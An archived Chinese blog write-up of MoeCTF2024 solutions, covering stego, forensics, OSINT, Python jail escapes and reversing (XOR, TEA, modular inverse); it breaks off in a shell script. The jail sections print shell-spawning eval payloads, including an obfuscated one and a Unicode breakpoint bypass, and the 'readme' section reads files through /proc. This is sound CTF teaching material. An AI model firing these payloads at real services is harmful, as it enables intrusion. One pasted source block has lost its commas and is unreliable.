---
title: MoeCTF2024-wp n0o0b
author: n0o0b
blog_name: n0o0b's blog - 程序可以逆向，人生可以吗
blog_url: https://www.n0o0b.com/
source_url: https://www.n0o0b.com/archives/moectf2024-wp
published_at: '2027-01-02'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- CTF
- writeup
summary: 文章近3w字，可能会比较卡，让子弹飞一会
license: 版权归原作者所有
content_hash: sha256:ea39b8a1c3941991a93f73e5e7392593ebfa9cf8b4f5b7bbb6a861d568e6cb25
---

> **原文标题**：MoeCTF2024-wp n0o0b
> **作者 / 博客**：n0o0b（[n0o0b's blog - 程序可以逆向，人生可以吗](https://www.n0o0b.com/)）
> **原文链接**：<https://www.n0o0b.com/archives/moectf2024-wp>
> **发布日期**：2027-01-02 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> **文章近3w字，可能会比较卡，让子弹飞一会吧**-------------- **包新的👆**

# 前言

有幸参加了moectf，拿下第11名，ak了web，re差俩题ak，后面忙了没时间做了
总之，学到了很多东西，感谢moe让一个web菜🐶接触到re的魅力，且爱上了re​，祝moectf越办越好

![image-20241012230010523](https://oss.n0o0b.com/img/202410122300729.png)

# 签到

![image-20240810103712011](https://oss.n0o0b.com/img/202408101037040.png)

# misc

## week 1

### signin

> - xdsec的小伙伴们和参赛者来上课，碰巧这一天签到系统坏了，作为**老师**的你，要帮他们*教师代签*。
> - 特殊提醒：luo同学今天好像在宿舍打游戏，不想来上课，这是严重的*缺勤*行为！！
> - 签到完成后点击左下角的完成按钮并点击完成，如果你做的是正确的，等待几秒钟就会出现flag！
> - 要是没正确签到，就无法拿到真正的flag哦。
> - flag 格式 moectf{[\da-zA-Z_!]+}

二维码是fake flag，luo缺勤，其他已签，完成拿flag

![image-20240810173151571](https://oss.n0o0b.com/img/202408101731881.png)

### 杂项入门指北

> 什么？！还没有看到flag？快去欣赏海报吧
>
> 推荐新生使用并尝试掌握赛博厨师——CTFer的瑞士军刀：<https://gchq.github.io/CyberChef/>
>
> 海报得到的内容以 moectf{}包裹提交

在海豹右侧

![image-20240810180259495](https://oss.n0o0b.com/img/202408101802548.png)

摩斯密码

![image-20240810180323834](https://oss.n0o0b.com/img/202408101803893.png)

### 罗小黑战记

> 小黑祝大家中秋快乐（拜个早秋）

gif，丢stegsolve，**Analyse**-**Frame Browser**

![image-20240810093400034](https://oss.n0o0b.com/img/202408100934179.png)

### ez_F5

010打开发现密码**no_password**和F5加密

![](https://oss.n0o0b.com/img/202408120102478.png)

利用**F5-steganography**工具

```cmd
java Extract suantouwangba.jpg -p no_password
```

![image-20240812005944820](https://oss.n0o0b.com/img/202408120059928.png)

output.txt中

moectf{F5_15_s0_lntere5t1n9}

### 捂住一只耳

音频中数字对于键盘上字母的列和行

![image-20240818155933745](https://oss.n0o0b.com/img/202408181627638.png)

### readme

> a veryveryveryveryveryveryveryvery simple reader 😇
>
> 关于验证码，示例：AAAAA+AAAAA=AAAAAAAAAA

实验得知，似乎文件名带flag就会被过滤，返回** Access denied try again**

查看`/proc/self/cmdline`查看内核命令行信息

> /proc储存进程信息，self为当前运行的进程
>
> [Linux /proc目录详解 - 滴水瓦 - 博客园 (cnblogs.com)](https://www.cnblogs.com/DswCnblog/p/5780389.html)

![屏幕截图 2024-08-23 213123](https://oss.n0o0b.com/img/202408241935495.png)

拿到源码位置`/usr/share/main.py`，查看源码

![屏幕截图 2024-08-23 213336](https://oss.n0o0b.com/img/202408241937183.png)

```python
import re
import os
MOTD = """馃構 Welcome to the veryveryveryveryveryveryveryvery simple challenge! If your terminal DO NOT support unicode it may be messed up!
馃コ You got a free hint!
--------------------------------------------------
fd = open("/tmp/therealflag" "r")
the_real_flag = fd.read().strip() # u can't catch me i am ________
os.system("rm /tmp/therealflag")
def handle(input print) -> NoReturn:
    pass # not implemented yet
def main():
    pass # not implemented yet
if __name__ == "__main__":
    main()
--------------------------------------------------
"""
fd = open("/tmp/therealflag" "r")
the_real_flag = fd.read().strip()  # u can't catch me i am ________
os.system("rm /tmp/therealflag")
def chall(input print):
    filename = input("馃 What file you want to view? ")
    if re.match(r".*[flag]{3}.*" filename):
        print("馃槨 Access denied try again")
    else:
        print(f"馃憤 Here is your file: {filename}" f"{open(filename 'r').read()}")
def handle(input print):
    import random
    import string
    print(
        "HTTP/1.1 302 Found\r\nLocation: https://lug.ustc.edu.cn/planet/2019/09/how-to-use-nc/\r\nContent-Length: 0\r\n\r\n===HTTP REQUEST PREVENT===\x00\033c"
    )
    try:
        print(MOTD)
        count = 0
        while True:
            captcha = "".join(
                random.choices(string.ascii_uppercase + string.digits k=6)
            )
            captcha2 = "".join(
                random.choices(string.ascii_uppercase + string.digits k=6)
            )
            if (
                input(
                    f"馃え Are you robot? Please enter '{captcha}'+'{captcha2}'=? to continue: "
                )
                .strip()
                .upper()
                != captcha + captcha2
            ):
                count += 1
                print("馃 Robot detected try again")
                if count > 5:
                    print("馃 Too many tries blocked")
                    break
                continue
            count = 0
            try:
                chall(input print)
            except Exception as e:
                print(f"馃 Error: {e}")
    except Exception as e:
        print(
            f"\033c ========== Unhandled Error! ==========\n馃ズ  We cannot recover from error: {e}\nChild process exited. Please reconnect or ask administrators for help if error persist"
        )
def conn_input(conn):
    def wrapped(prompt: str / *args **kwargs) -> str:
        conn.send(prompt.encode(encoding="utf-8"))
        return conn.recv(1024).decode().strip()
    return wrapped
def conn_print(conn):
    def wrapped(*args **kwargs):
        conn.send(("\n".join(map(str args)) + "\n").encode(encoding="utf-8"))
    return wrapped
def main():
    import socket
    print("[Info] Server starting")
    sock = socket.socket(socket.AF_INET socket.SOCK_STREAM)
    try:
        sock.bind(("0.0.0.0" 9999))
        sock.listen(1)
        while True:
            try:
                conn addr = sock.accept()
                print(f"[Info] Connected with {addr}")
                handle(conn_input(conn) conn_print(conn))
            except Exception as e:
                print(f"[Error] {e}")
    except KeyboardInterrupt:
        print("[Info] Server stopped")
    finally:
        sock.close()
        print("[Info] Server closed")
if __name__ == "__main__":
    main()
```

拿了源码也无能为力，文件已经被删了

然鹅，实际上并没有被完全删除，如删！当socket启动时，这个python就一直保持运行状态，而通过open函数新打开的文件在文件描述符`/proc/{pid}/fd/3`，直到进程结束

不多说，这两个链接比我清楚

> [系统调用 - open 系统调用的实现 - 《Linux 内核揭秘（中文版）》 - 书栈网 · BookStack](https://www.bookstack.cn/read/linux-insides-zh/SysCall-linux-syscall-5.md)
>
> [彻底弄懂 Linux 下的文件描述符（fd） | 半亩方塘 ([handongke.github.io](http://handongke.github.io))]([https://handongke.github.io/2020/08/14/彻底弄懂](https://handongke.github.io/2020/08/14/%E5%BD%BB%E5%BA%95%E5%BC%84%E6%87%82) Linux 下的文件描述符（fd）/#5、Python中文件描述符的使用)

实验：

![image-20240824220844340](https://oss.n0o0b.com/img/202408242208438.png)

![image-20240824220851124](https://oss.n0o0b.com/img/202408242208219.png)

## week 2

搜索西安雄峰集团，找到其官网[陕西护栏安装_陕西钢结构工程_陕西装配式房屋厂家_陕西工业产业园开发建设_陕西雄峰实业集团 (xfsyjt.com)](http://www.xfsyjt.com/#%E7%BD%91%E7%AB%99%E9%A6%96%E9%A1%B5)

熟悉的大厦

![image-20240903225336997](https://oss.n0o0b.com/img/202409032253449.png)

![image-20240903225455802](https://oss.n0o0b.com/img/202409032254030.png)

找到地址：西安经济技术开发区凤城十二路富尔顿**B座23层

![image-20240903225608180](https://oss.n0o0b.com/img/202409032256439.png)

对应ABC三个座，中间那个就是雄峰集团，红框确定视角方位

![image-20240904005557632](https://oss.n0o0b.com/img/202409040055920.png)

![image-20240904010051407](https://oss.n0o0b.com/img/202409040101267.png)

俩吉的堡幼儿园，跟我读——di的

![image-20240904010502386](https://oss.n0o0b.com/img/202409040105579.png)

### The upside and down

> Stranger things看入迷了，不知道从哪里潜入the upside and down（异世界）来拯救霍金斯小镇，入口就在此题！
>
> flag 格式 以moectf{}包裹

根据题目名字颠倒文件

```python
with open('the_upside_and_down.hex','rb') as f:
   with open('flag','wb') as g:
      g.write(f.read()[::-1])
```

发现文件头是89 50 4e 47(png)高4bit和低4bit互换

![image-20240905230539336](https://oss.n0o0b.com/img/202409052305517.png)

```python
f = open('flag',"rb")
f = f.read()
for i in f:
    ans = str(hex(i))[2:][::-1]
    if len(ans) == 1:
        ans = ans + '0'
    print(ans,end='')
```

![image-20240905231514703](https://oss.n0o0b.com/img/202409052315902.png)

![image-20240905231624189](https://oss.n0o0b.com/img/202409052316324.png)

### 解不完的压缩包

> 玩过俄罗斯套娃吗，就和那一样，不过最后有一点**小惊喜**哦，加油吧

脚本解套

```python
import zipfile
import os

def extract_nested_zip(zip_path, extract_to):
    # 初始化路径变量
    current_zip_path = zip_path
    current_extract_to = extract_to

    for i in range(1000):  # 假设最多有1000层
        with zipfile.ZipFile(current_zip_path, 'r') as zip_ref:
            # 获取所有文件列表
            file_list = zip_ref.namelist()

            # 检查是否只有一个文件且是ZIP文件
            if len(file_list) == 1 and file_list[0].lower().endswith('.zip'):
                next_zip_name = file_list[0]
                next_extract_to = os.path.join(current_extract_to, f'extracted_{i}')

                # 创建目录
                os.makedirs(next_extract_to, exist_ok=True)

                # 解压当前层
                zip_ref.extract(next_zip_name, next_extract_to)

                # 更新路径变量，准备处理下一层
                current_zip_path = os.path.join(next_extract_to, next_zip_name)
                current_extract_to = next_extract_to
            else:
                # 如果不是符合条件的嵌套ZIP文件结构，停止
                print(f"Reached non-nested ZIP or multiple files at level {i}.")
                break

    print(f"Extraction completed. Final extraction directory: {current_extract_to}")

# 使用方式
zip_path = r"D:\CTF\moectf2024\misc\999\999.zip"  # 修改为你的最外层ZIP文件路径
extract_to = r"D:\CTF\moectf2024\misc\999\1" # 修改为你想解压到的目录
extract_nested_zip(zip_path, extract_to)
```

解压出`ccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccrc.zip`

压缩包被加密，爆也爆不出密码，文件名提示cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccrc

winRAR打开发现pwd由4个2字节的文件组成，这样我们就可以换一个思路，CRC32是由文件内容计算而来的，用于检验文件，具有唯一性，而pwd文件仅7字节，我们可以碰撞文件CRC32得出那俩字节是啥

![](https://oss.n0o0b.com/img/202409082217939.png)

使用工具碰撞

![image-20240908222548169](https://oss.n0o0b.com/img/202409082225346.png)

### the_secret_of_snowball

> - 啊哦，captain rabbit被抓走了，最后留下的下机密就在图片里，怎么打不开，是被家宠破坏了吗，复仇计划无法进行？no way！想尽办法恢复图片，找到前一半flag，前往下水道王国 。
> - captain rabbit留下的最后一张图片，会有后一部分遗言？（~~老大不会game over的（确信）~~，快找找吧！
> - flag模式 moectf{机密~}

修复图片，jpg文件头FF D8 FF

![image-20240908234103770](https://oss.n0o0b.com/img/202409082341944.png)

拿到第一段

![image-20240908234244010](https://oss.n0o0b.com/img/202409082342280.png)

文件尾有key

![image-20240908234337896](https://oss.n0o0b.com/img/202409082343077.png)

base64解密Welc0me_t0_the_secret_life_0f_Misc!

![image-20240908234403637](https://oss.n0o0b.com/img/202409082344824.png)

## week 3

### ez_Forensics

> 某天，ubw亲眼看着npm在cmd中输入命令，将flag写入了flag.txt，然后删除了flag.txt。npm自信地认为没有人能够获取这道题的flag。然而，npm并没有料到，在他关闭cmd前，ubw及时保存了电脑的内存镜像。

内存取证，使用volatility工具

查看镜像信息

```cmd
 volatility -f flag.raw imageinfo
```

![image-20240831152145983](https://oss.n0o0b.com/img/202408311521171.png)

查看cmd命令历史

```cmd
volatility -f flag.raw --profile=Win7SP1x64 cmdscan
```

![image-20240831152148862](https://oss.n0o0b.com/img/202408311521992.png)

### ctfer2077②

> 为了拯救T-bug和杰克，你不得不和某个联觉信标被更改的系统达成合作，它帮你改写剧情，而你帮它拿到一个关键的key。“key在这个加密卷里，我只知道密码是’法治富强自由富强和谐平等和谐平等法治法治和谐富强法治文明公正自由’，他宝贝的，只能靠你自己解密了。” 请将得到的flag以moectf{}包裹提交

解密出

![image-20240831172251721](https://oss.n0o0b.com/img/202408311722854.png)

![image-20240831172211250](https://oss.n0o0b.com/img/202408311722376.png)

Diskgenius打开，发现无flag，大概率被删了，试着恢复一下

> 在磁盘中只要该位置不被覆写，该段数据只会被标记删除

![屏幕截图 2024-08-31 172534](https://oss.n0o0b.com/img/202409010223782.png)

小鹤.txt中有加密信息

![屏幕截图 2024-08-31 172625](https://oss.n0o0b.com/img/202409010223559.png)

根据名字和内容，发现是[小鹤双拼](https://flypy.com/)

![image-20240901022200786](https://oss.n0o0b.com/img/202409010222882.png)

### 时光穿梭机

> 大量的铯废料堆积，能量放射过高，划出时间裂缝，sparkle穿越到1946年4月20日的伦敦，一脸茫然的她捡到一张当地知名的画报，上面写着国内的消息，知名古墓被开！？正当疑惑时，一眨眼又穿梭到2024年8月23日的该古墓遗址公园，反复的时空穿梭令她心口绞痛，从公园正门夺门而出，来到正对的中医院，大夫热心地治好了心痛之疾，眨眼间又穿梭到家，打开电脑，记录下这段神奇的经历！
>
> wait a minute!还没有付给大夫医疗费用，可记忆只剩下了这些，你能帮帮她吗？
>
> //以上故事内容纯属虚构，请按照提示作答。
>
> flag内容为中医院前三个汉字的小写拼音，整个汉字拼音之间以_连接，flag内容以moectf{}包裹

一开始根据提示伦敦知名画报定位《伦敦新闻画报》，找到[伦敦新闻画报历史档案，1842-2003 年 (gale.com)](https://www.gale.com/c/illustrated-london-news-historical-archive)和[Results for ‘1946’ | Between 1st Jan 1900 and 31st Dec 1949 | Illustrated London News | Publication | British Newspaper Archive](<https://www.britishnewspaperarchive.co.uk/search/results/1900-01-01/1949-12-31?basicsearch=1946&exactsearch=false&retrievecountrycounts=false&newspapertitle=illustrated> london news)，近在咫尺，可惜要钱，川大和中山大学电子图书馆是买了gale，可惜我不配，咸鱼35块，最后找《遗失在西方的中国史:《伦敦新闻画报》记录的民国1926-1949》，翻到如下

![image-20240919203136855](https://oss.n0o0b.com/img/202409192031146.png)

王谦翻译有误，检索英文发现是王建

![image-20240919204956156](https://oss.n0o0b.com/img/202409192049360.png)

谷歌地图搜不到，还是百度地图靠谱

![image-20240919204820347](https://oss.n0o0b.com/img/202409192048497.png)

秉安堂也不对，放大发现旁边还有一个汉方堂，ORZ

![image-20240919213314551](https://oss.n0o0b.com/img/202409192133722.png)

## week 4

### so many ‘m’

> 不是，怎么这么乱啊，这让我怎么做题

字频统计

```python
from collections import Counter

# 输入字符串
input_string = "a!{ivlotzkEm{CtsvEpbDkwexsotyMuECs!mvlhmenrhwpMh0leydsMbC#CC}sii}tkb}ugCD{zlEeT#kyC0fbukglpopmaekbEthmjcMdsgkvmTnC}eot#dcf{ec@ccgqpfqMycysMuuou!en#{g0cDmoyxTCMgt{joT{jnl0rhoklCe{n0CnxprydeaTg0r{avkEjckjEsxhaohs{Trbkr!ffqip444uwrc}nnevgtCT{jCipogtipzdeDiqsy44rMfj{MzCw#qwg{T4m{cuk!hwuncxdmddeurtsojakrjC#vTDd}0poTT@c!DftjwuDp@mcuheeDtfao!iEcEq}kcf#Mpcam{mml4i4mpDnedamcwtC0nem{mDotnmp4jf@TpxfqMoiqwtdijDfimmCzmxe#gsTu{poeTEhD!u0anvTTTbbi{q}zapcksMifDlovoeac@{0keh0dg{Mi!@tfftqitmuMoMcuTpmcgnmozyrrv#zfmzmetyxxa0wczE}eoD{xcMnoCuebu0otdusiDknfvo0{fEsMftzT!eoslegbypspC4vkxm#uaf@acuemhMyiDou#at0rfl4a}0ixeEktws}pMCfCigaTafg}ffssmwwuTkTuls0{M@c4e@{D{tuorzmyqptChpngkeCohCCMTwqctinc0mcjemclv@cMoqf00poarte@oqmuysm#mo{et4kcCpcgcT}vD}m!g4{E0!Mol0fpo!{srT0pf{cMuCx0bp{ftTmExcrn}0etonez!@C4tfa4aM00siztb@fomfD#{#tMbo@jgb4CM0dEk0tea4aMCafn"

# 计算字符频率
char_frequencies = Counter(input_string)

# 按频率排序（频率降序，字符升序）
sorted_by_frequency = dict(sorted(char_frequencies.items(), key=lambda x: (-x[1], x[0])))
flag=""
# 输出结果
for char, freq in sorted_by_frequency.items():
    print(f"'{char}': {freq}")
    flag+=char
print(flag)
```

注意``` M``p ```同频，按字母顺序

![image-20240831155633227](https://oss.n0o0b.com/img/202408311556332.png)

### Abnormal lag

> 某天，npm正欣赏着刚从某网站上下载的歌曲，却发现这首歌的开头与结尾都有不正常卡顿，聪明的你能发现这其中的问题吗
>
> flag格式:moectf{[\da-f-]+}

Audacity分析音频

![image-20240831161755307](https://oss.n0o0b.com/img/202408311617543.png)

![image-20240831161801406](https://oss.n0o0b.com/img/202408311618629.png)

顺序为左声道-右声道

题目说明为flag内容0-9，a-f

### ctfer2077①

> 某天晚上，你在通宵速通荒坂大楼，然后你猝死了（
>
> 再睁眼你发现你坐在一辆车中，正在被公司的人追杀，正当你不知道怎么办时，脑海里突然出现一道声音"欢迎来到ctfer2077，请开始解决你的第一题"，说着你的脑子连入了一张图片
>
> 注：flag格式:moectf{[\da-z-]+}

stegsolve red0 lsb

![image-20240831164142888](https://oss.n0o0b.com/img/202408311641988.png)

![image-20240831164150756](https://oss.n0o0b.com/img/202408311641871.png)

### ctfer2077③

> 终于到最后一章了，干爆亚当·重锤，想不出文案了，开摆
>
> 狡猾的出题人因为不想让你们做出来，将附件上传到了服务器上，不过还好有Alt帮你获取了这段流量，接下来，就靠你自己了
>
> 注：请将最终结果以_分离并包上moectf{}提交
>
> gif图来源：b站up@炸鸡QwQ

分离出upload

![image-20240901024121826](https://oss.n0o0b.com/img/202409010241937.png)

解压在gif中找到key:C5EZFsC6

![image-20240901024126067](https://oss.n0o0b.com/img/202409010241167.png)

发现key不是zip的

音频文件名为brainfuck，mp3类型，MP3Stego工具解一下

```
./MP3StegoDecode.exe -X -P C5EZFsC6 brainfuck.mp3
```

解出brainfuck.mp3.txt中brainfuck加密

```
+++++ +++[- >++++ ++++< ]>+++ +++++ .<+++ +[->- ---<] >---. <++++ +++[-
>++++ +++<] >+.<+ ++++[ ->--- --<]> ----- -.<++ +[->+ ++<]> +++++ +.<++
+[->- --<]> -.<++ ++[-> ----< ]>--- -.<++ ++++[ ->+++ +++<] >++++ +.<
```

解出H5gHWM9b

![image-20240901031048687](https://oss.n0o0b.com/img/202409010310849.png)

解压完zip，发现又是讨厌的小人

![image-20240901033728510](https://oss.n0o0b.com/img/202409010337650.png)

网上还找到一个盗版的，害我不浅

![img](https://oss.n0o0b.com/img/202409010324712.png)

还好我有库存(p是不一样的)

![跳舞小人](https://oss.n0o0b.com/img/202409010406473.png)

```dec
peopledancinghappily
```

答案大写，`_`分开

```flag
moectf{PEOPLE_DANCING_HAPPILY}
```

### moejail_lv1

> veryveryveryveryvery simple python jail 😋
>
> **本题存在超多解法，所以不用问预期是什么了**

沙盒逃逸

源代码

```python
import re
CONFIG_USE_FORK = True
MOTD = """馃構 Welcome to the ez python jail!"""
def my_safe_eval(code):
    if re.match(r"os|system|[\\\+]", code):
        return "Hacked By Rx"
    return eval(code)
def chall(input, print):
    code: str = input("Give me your payload:")
    if len(code) > 100:
        print("Too long code, Sry!")
        return
    value = my_safe_eval(code)
    print(value)
def handle(input, print):
    import random
    import string
    print(
        "HTTP/1.1 302 Found\r\nLocation: https://lug.ustc.edu.cn/planet/2019/09/how-to-use-nc/\r\nContent-Length: 0\r\n\r\n===HTTP REQUEST PREVENT===\x00\033c"
    )
    try:
        print(MOTD)
        count = 0
        while True:
            captcha = "".join(
                random.choices(string.ascii_uppercase + string.digits, k=6)
            )
            captcha2 = "".join(
                random.choices(string.ascii_uppercase + string.digits, k=6)
            )
            if (
                input(
                    f"馃え Are you robot? Please enter '{captcha}'+'{captcha2}'=? to continue: "
                )
                .strip()
                .upper()
                != captcha + captcha2
            ):
                count += 1
                print("馃 Robot detected, try again")
                if count > 5:
                    print("馃 Too many tries, blocked")
                    break
                continue
            count = 0
            try:
                chall(input, print)
            except Exception as e:
                print(f"馃 Error: {e}")
    except Exception as e:
        print(
            f"\033c ========== Unhandled Error! ==========\n馃ズ  We cannot recover from error: {e}\nChild process exited. Please reconnect or ask administrators for help if error persist"
        )
def daemon_main():
    import os
    import socket
    import subprocess
    print("[Info] Server starting")
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    pwd = os.path.dirname(__file__)
    script = open(__file__, "rb").read()
    self_fd = os.memfd_create("main")
    os.write(self_fd, script)
    os.lseek(self_fd, 0, os.SEEK_SET)
    os.chmod(self_fd, 0o444)
    try:
        sock.bind(("0.0.0.0", 9999))
        sock.listen(1)
        while True:
            try:
                conn, addr = sock.accept()
                print(f"[Info] Connected with {addr}")
                fd = conn.fileno()
                subprocess.Popen(
                    [
                        "python",
                        "/proc/self/fd/{}".format(self_fd),
                        "fork",
                    ],
                    stdin=fd,
                    stdout=fd,
                    stderr=fd,
                    pass_fds=[self_fd],
                    cwd=pwd,
                    env=os.environ,
                )
            except Exception as e:
                print(f"[Error] {e}")
    except KeyboardInterrupt:
        print("[Info] Server stopped")
    finally:
        sock.close()
        print("[Info] Server closed")
if __name__ == "__main__":
    import sys
    if len(sys.argv) == 2 and sys.argv[1] == "fork":
        del sys
        handle(input, print)
    else:
        daemon_main()
```

```cmd
__import__('os').system('/bin/sh')
```

```shell
du -ah /|grep flag
cat /tmp/.there*
```

![image-20240902163800162](https://oss.n0o0b.com/img/202409021638279.png)

### moejail_lv2

> easy pyjail again

回显似乎一直在清屏

原因是`\x1b\63`在搞鬼，ESC c即[ANSI转义序列](https://zh.wikipedia.org/wiki/ANSI%E8%BD%AC%E4%B9%89%E5%BA%8F%E5%88%97)RIS – 重置为初始状态（Reset to Initial State），

作用： 将设备重置为原始状态。可能包括（如果适用的话）：重置图形格式，清除制表符，重置为默认字体等等。

![image-20240902204430099](https://oss.n0o0b.com/img/202409022044255.png)

执行以下会清屏

```shell
echo $'\x1b\x63'
```

验证码太烦人了，过验证码交互脚本

```python
from pwn import *
import re
# 定义目标IP和端口
HOST = '127.0.0.1'
PORT = 64438
p = remote(HOST, PORT)

while 1:
    t=p.recvuntil(b"enter")
    text = p.recvuntil(b"?")    # 使用正则表达式提取
    matches = re.findall(r"[A-Z0-9]+", text.decode())

    # 输出提取结果
    CAPTCHA = ''.join(matches).encode()
    # 设置日志级别为INFO，显示交互过程
    p.sendline(CAPTCHA)
    t = p.recvuntil(b":")

    p.send(input().encode()+b"\n")
    t = p.recvuntil(b":")

    t=p.recvuntil(b"\n").decode().replace("\n","")
    print(t)
# 启动交互模式
p.interactive()
```

b、d、"、'都被ban了

![image-20240902220249818](https://oss.n0o0b.com/img/202409022202933.png)

构造字符串

![屏幕截图 2024-09-02 235228](https://oss.n0o0b.com/img/202409032109049.png)

```
__import__(chr((True+True+True)**(True+True+True)*len(repr(True))+True+True+True)+chr((True+True+True)**(True+True+True)*len(repr(True))+(True+True+True+True+True+True+True))).system(chr((True+True+True)**(True+True+True)*len(repr(True))+(True+True+True+True+True+True+True))+chr((True+True+True)**(True+True+True)*len(repr(True))-len(repr(True))))
```

![image-20240903004542968](https://oss.n0o0b.com/img/202409030045091.png)

> ps.做完第二天发现改题了，去了ESC c，给了过滤hint：if re.search(r’["‘0-8bd]|[^\x00-\xff]’, code): print(“Nope”)
>
> 9没被过滤，可恶，大意了

### moejail_lv3

> still ez pyjail…
>
> if re.search(r"[A-z0-9]", code): print(“Nope”)

unicode+breakpoint()绕过

```python
𝘣𝘳𝘦𝘢𝘬𝘱𝘰𝘪𝘯𝘵()
```

![image-20240903210340110](https://oss.n0o0b.com/img/202409032103225.png)

# re

## week 1

### xor

![image-20240810102213791](https://oss.n0o0b.com/img/202408101022895.png)

无壳直接ida，F5反编译

```c++
int __fastcall main(int argc, const char **argv, const char **envp)
{
  FILE *v3; // rax
  __int64 i; // rax
  char Buffer[16]; // [rsp+20h] [rbp-48h] BYREF
  __int128 v7; // [rsp+30h] [rbp-38h]
  __int64 v8; // [rsp+40h] [rbp-28h]
  int v9; // [rsp+48h] [rbp-20h]
  char v10; // [rsp+4Ch] [rbp-1Ch]

  sub_140001010("Input Your Flag moectf{xxx} (len = 45) \n");
  v8 = 0i64;
  *(_OWORD *)Buffer = 0i64;
  v9 = 0;
  v7 = 0i64;
  v10 = 0;
  v3 = _acrt_iob_func(0);
  fgets(Buffer, 45, v3);
  for ( i = 0i64; i < 44; ++i )
  {
    if ( ((unsigned __int8)Buffer[i] ^ 0x24) != byte_1400022B8[i] )
    {
      sub_140001010("FLAG is wrong!\n");
      system("pause");
      exit(0);
    }
  }
  sub_140001010("FLAG is RIGHT!\n");
  system("pause");
  return 0;
}
```

![image-20240810102637187](https://oss.n0o0b.com/img/202408101026236.png)

异或，flag每一位与0x24异或完应当等于**byte_1400022B8**储存的值

看看**byte_1400022B8**

![image-20240810102931508](https://oss.n0o0b.com/img/202408101029541.png)

异或运算可逆，写个python脚本逆回去

![image-20240810220244024](https://oss.n0o0b.com/img/202408102202089.png)

```pyton
for i in range(0x1400022B8,0x1400022e4):
	print(chr(idc.get_wide_byte(i)^0x24),end="")
```

### TEA

> 什么是 [TEA 加密算法](https://en.wikipedia.org/wiki/Tiny_Encryption_Algorithm)，是我喝的茶吗？

无壳

![image-20240810220633418](https://oss.n0o0b.com/img/202408102206513.png)

看到delta9E3779B，tea加密

![image-20240815192029500](https://oss.n0o0b.com/img/202408151920637.png)

key 为 [1702060386, 1870148662, 1634038898, 1634038904]

加密数据为[676078132,957400408]

c解密

```c
#include <stdio.h>
#include <stdint.h>

void decrypt(uint32_t* v, uint32_t* k) {
	uint32_t v0 = v[0], v1 = v[1], sum = 0xC6EF3720, i;	//这里的sum是0x9e3779b9*32后截取32位的结果，截取很重要。
	uint32_t delta = 0x9e3779b9;
	uint32_t k0 = k[0], k1 = k[1], k2 = k[2], k3 = k[3];
	for (i = 0;i < 32;i++) {
		v1 -= ((v0 << 4) + k2) ^ (v0 + sum) ^ ((v0 >> 5) + k3);
		v0 -= ((v1 << 4) + k0) ^ (v1 + sum) ^ ((v1 >> 5) + k1);
		sum -= delta;
	}
	v[0] = v0;v[1] = v1;
}

int main()
{
	uint32_t v[2] = { 676078132,957400408 }, k[4] = { 1702060386,1870148662,1634038898,1634038904 };
	decrypt(v, k);
	printf("xxxxxxxx yyyyzzzz:%x %x\n", v[0], v[1]);
	return 0;
}
```

python解密

```python
from ctypes import *

def decrypt(v, k):
    v0 = c_uint32(v[0])
    v1 = c_uint32(v[1])
    delta = 0x9e3779b9
    sum1 = c_uint32(delta * 32)
    for i in range(32):
        v1.value -= ((v0.value << 4) + k[2]) ^ (v0.value + sum1.value) ^ ((v0.value >> 5) + k[3])
        v0.value -= ((v1.value << 4) + k[0]) ^ (v1.value + sum1.value) ^ ((v1.value >> 5) + k[1])
        sum1.value -= delta
    return v0.value, v1.value

if __name__ == '__main__':
    enc = [676078132,957400408]
    key = [1702060386, 1870148662, 1634038898, 1634038904]
    dec = decrypt(enc, key)
    print("xxxxxxxx yyyyzzzz:%x %x"%(dec[0],dec[1]))
```

### 逆向工程进阶之北

```c
void flag_encryption(unsigned char* input)
{
size_t len = strlen((const char*)input);
if (len != 44)
{
std::cout << "length error!";
return;
}
unsigned int* p = (unsigned int*)input;
for (int i = 0; i < 11; i++)
{
*(p + i) = (*(p + i) * 0xccffbbbb + 0xdeadc0de) ^ 0xdeadbeef + 0xd3906;
std::cout << ", 0x" << std::hex << *(p + i) << ' ';
}
std::cout << std::endl;
// 0xb5073388 , 0xf58ea46f , 0x8cd2d760 , 0x7fc56cda , 0x52bc07da , 0x29054b48 ,
0x42d74750 , 0x11297e95 , 0x5cf2821b , 0x747970da , 0x64793c81
}
int main()
{
unsigned char a[] = "moectf{f4k3__flag__here_true_flag_in_s3cr3t}";
flag_encryption(a);
return 0;
}
```

![image-20240816020545572](https://oss.n0o0b.com/img/202408160205658.png)

计算出`0xdeadbeef`在有限域(`unsigned int`范围：0 ~2^{32})即**mod 0x100000000**下的乘法逆元为`0x8d61d173`

c解密

```c
#include <stdio.h>
#include <stdint.h>
#include<iostream>

void flag_decryption(unsigned int* input)
{
	for (int i = 0; i < 11; i++)
	{
		*(input + i) = ((*(input + i)  ^ 0xdeadbeef + 0xd3906) - 0xdeadc0de) * 0x8d61d173;
	}
	std::cout << (char*)input;
	// 0xb5073388 , 0xf58ea46f , 0x8cd2d760 , 0x7fc56cda , 0x52bc07da , 0x29054b48 ,0x42d74750, 0x11297e95, 0x5cf2821b, 0x747970da, 0x64793c81
}
int main()
{

	unsigned int enc[] = {0xb5073388, 0xf58ea46f, 0x8cd2d760, 0x7fc56cda, 0x52bc07da, 0x29054b48, 0x42d74750, 0x11297e95, 0x5cf2821b, 0x747970da, 0x64793c81};
	flag_decryption(enc);
	return 0;
}
```

![image-20240816021618313](https://oss.n0o0b.com/img/202408160216406.png)

### SecretModule

> 一个奇怪的模块，隐藏着关于某场黑客比赛的秘密……
>
> 请使用Magisk Manager或同样实现的管理器(如KernelSU本题仅在KernelSU进行了测试)刷入

```sh
testk() {
  echo "Welcome to the Secret module!But before you begin,you need to prove your self."
  (/system/bin/getevent -lc 1 2>&1 | /system/bin/grep VOLUME | /system/bin/grep " DOWN" > $MODPATH/events) || return 1
  return 0
}

choose() {
  while true; do
    /system/bin/getevent -lc 1 2>&1 | /system/bin/grep VOLUME | /system/bin/grep " DOWN" > $MODPATH/events
    if (`cat $MODPATH/events 2>/dev/null | /system/bin/grep VOLUME >/dev/null`); then
      break
    fi
  done
  if (`cat $MODPATH/events 2>/dev/null | /system/bin/grep VOLUMEUP >/dev/null`); then
    echo "114514"
  else
    echo "1919810"
  fi
}

if testk; then
